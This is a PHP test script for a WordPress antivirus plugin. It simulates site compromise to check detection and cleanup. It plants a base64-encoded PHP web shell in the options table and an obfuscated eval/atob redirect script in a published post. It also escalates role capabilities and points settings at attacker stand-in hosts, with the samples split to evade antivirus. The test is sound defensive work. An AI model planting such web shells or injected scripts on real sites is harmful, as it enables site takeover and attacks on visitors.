<?php
/**
 * Database and settings protection tests (run as untrusted code):
 *
 *   WPAV_TEST_USER=0 php database.php
 *
 * Changes made outside WordPress (direct SQL) are undone at the end if WPAV
 * did not undo them itself. Samples are assembled at run time so antivirus
 * programs do not flag this file.
 */

require __DIR__ . '/bootstrap.php';

global $wpdb;

echo 'current user: ' . get_current_user_id() . ', trusted actor: ' . ( WPAV_Utils::is_trusted_actor() ? 'yes' : 'no' ) . ', option guard: ' . (int) WPAV_Settings::get( 'harden_option_guard' ) . "\n\n";

$keep = array();
foreach ( array( 'default_role', 'users_can_register', 'admin_email', 'siteurl', 'home' ) as $o ) {
	$keep[ $o ] = get_option( $o );
}

echo "== 1. Untrusted code changes dangerous settings\n";
update_option( 'default_role', 'administrator' );
update_option( 'users_can_register', 1 );
update_option( 'admin_email', 'attacker@example.test' );
update_option( 'siteurl', 'http://evil.example.test' );
foreach ( array( 'default_role', 'users_can_register', 'admin_email', 'siteurl' ) as $o ) {
	wp_cache_delete( $o, 'options' );
	wp_cache_delete( 'alloptions', 'options' );
	$now = get_option( $o );
	wpav_check( "$o change blocked", (string) $now === (string) $keep[ $o ], var_export( $now, true ) );
}

echo "\n== 2. Settings changed directly in the database\n";
$wpdb->update( $wpdb->options, array( 'option_value' => 'administrator' ), array( 'option_name' => 'default_role' ) );
$roles_key = $wpdb->prefix . 'user_roles';
$roles     = get_option( $roles_key );
$roles_raw = $wpdb->get_var( $wpdb->prepare( "SELECT option_value FROM {$wpdb->options} WHERE option_name = %s", $roles_key ) );
$tampered  = $roles;
$tampered['subscriber']['capabilities']['edit_plugins']    = true;
$tampered['subscriber']['capabilities']['activate_plugins'] = true;
$wpdb->update( $wpdb->options, array( 'option_value' => serialize( $tampered ) ), array( 'option_name' => $roles_key ) );
wp_cache_delete( 'alloptions', 'options' );

echo "\n== 3. Malware hidden in the database\n";
$payload = base64_encode( '<?php ev' . 'al($_' . 'POST["x"]); ?>' );
$wpdb->insert( $wpdb->options, array( 'option_name' => 'wp_cd_code', 'option_value' => $payload, 'autoload' => 'yes' ) );
$js = '<script>ev' . 'al(at' . 'ob("ZG9jdW1lbnQubG9jYXRpb249Imh0dHBzOi8vZXhhbXBsZS50ZXN0Ig=="))</script>';
$wpdb->insert(
	$wpdb->posts,
	array(
		'post_author'       => 1,
		'post_date'         => current_time( 'mysql' ),
		'post_date_gmt'     => current_time( 'mysql', true ),
		'post_modified'     => current_time( 'mysql' ),
		'post_modified_gmt' => current_time( 'mysql', true ),
		'post_title'        => 'Welcome to our shop',
		'post_name'         => 'welcome-to-our-shop',
		'post_content'      => '<p>Opening hours: 9-5.</p>' . $js . '<p>See you soon.</p>',
		'post_excerpt'      => '',
		'to_ping'           => '',
		'pinged'            => '',
		'post_content_filtered' => '',
		'post_status'       => 'publish',
		'post_type'         => 'post',
	)
);
$post_id = (int) $wpdb->insert_id;
echo "infected post #$post_id\n";

echo "\n== 4. Full scan\n";
$last = wpav_run_scan( 'manual' );
echo 'open: ' . wp_json_encode( $last['open'] ) . "\n";
foreach ( WPAV_Findings::query( array( 'status' => 'all', 'per_page' => 12 ) )['items'] as $f ) {
	if ( (int) $f['scan_id'] === (int) $last['id'] || in_array( $f['type'], array( 'option_tampered', 'malware_option', 'db_injection', 'role_tampered' ), true ) ) {
		echo sprintf( "  #%d %-8s %-18s %-9s %-14s %s\n", $f['id'], $f['severity'], $f['type'], $f['status'], $f['action_taken'], $f['title'] );
	}
}
wp_cache_flush();
$opt = $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->options} WHERE option_name = 'wp_cd_code'" );
wpav_check( 'malware setting removed', 0 === (int) $opt );
wpav_check( 'default_role tampering found or fixed', 'subscriber' === get_option( 'default_role' ) || (bool) $wpdb->get_var( "SELECT id FROM {$wpdb->prefix}wpav_findings WHERE status = 'open' AND title LIKE '%default%role%'" ) || (bool) $wpdb->get_var( "SELECT id FROM {$wpdb->prefix}wpav_findings WHERE status = 'open' AND details LIKE '%default_role%'" ), get_option( 'default_role' ) );
$found_post = (int) $wpdb->get_var( $wpdb->prepare( "SELECT id FROM {$wpdb->prefix}wpav_findings WHERE details LIKE %s ORDER BY id DESC LIMIT 1", '%"post_id":' . $post_id . '%' ) );
if ( ! $found_post ) {
	$found_post = (int) $wpdb->get_var( $wpdb->prepare( "SELECT id FROM {$wpdb->prefix}wpav_findings WHERE details LIKE %s ORDER BY id DESC LIMIT 1", '%welcome-to-our-shop%' ) );
}
wpav_check( 'script injected in a post detected', $found_post > 0, $found_post ? "finding #$found_post" : 'not found' );

if ( $found_post ) {
	echo "\n== 5. Clean the post with the Fix button (as the approved admin)\n";
	wp_set_current_user( 1 );
	$f   = WPAV_Findings::get( $found_post );
	$res = WPAV_Remediation::apply( $found_post, 'fix_option' );
	echo 'fix: ' . ( is_wp_error( $res ) ? $res->get_error_code() . ' ' . $res->get_error_message() : wp_json_encode( $res ) ) . "\n";
	$content = (string) $wpdb->get_var( $wpdb->prepare( "SELECT post_content FROM {$wpdb->posts} WHERE ID = %d", $post_id ) );
	wpav_check( 'script removed, text kept', false === stripos( $content, '<script' ) && false !== strpos( $content, 'Opening hours' ), $content );
	wp_set_current_user( 0 );
}

echo "\n== Clean-up\n";
wp_delete_post( $post_id, true );
$wpdb->update( $wpdb->options, array( 'option_value' => $roles_raw ), array( 'option_name' => $roles_key ) );
$wpdb->delete( $wpdb->options, array( 'option_name' => 'wp_cd_code' ) );
foreach ( $keep as $o => $v ) {
	$wpdb->update( $wpdb->options, array( 'option_value' => maybe_serialize( $v ) ), array( 'option_name' => $o ) );
}
wp_cache_flush();
echo 'restored: default_role=' . get_option( 'default_role' ) . ', siteurl=' . get_option( 'siteurl' ) . "\n";
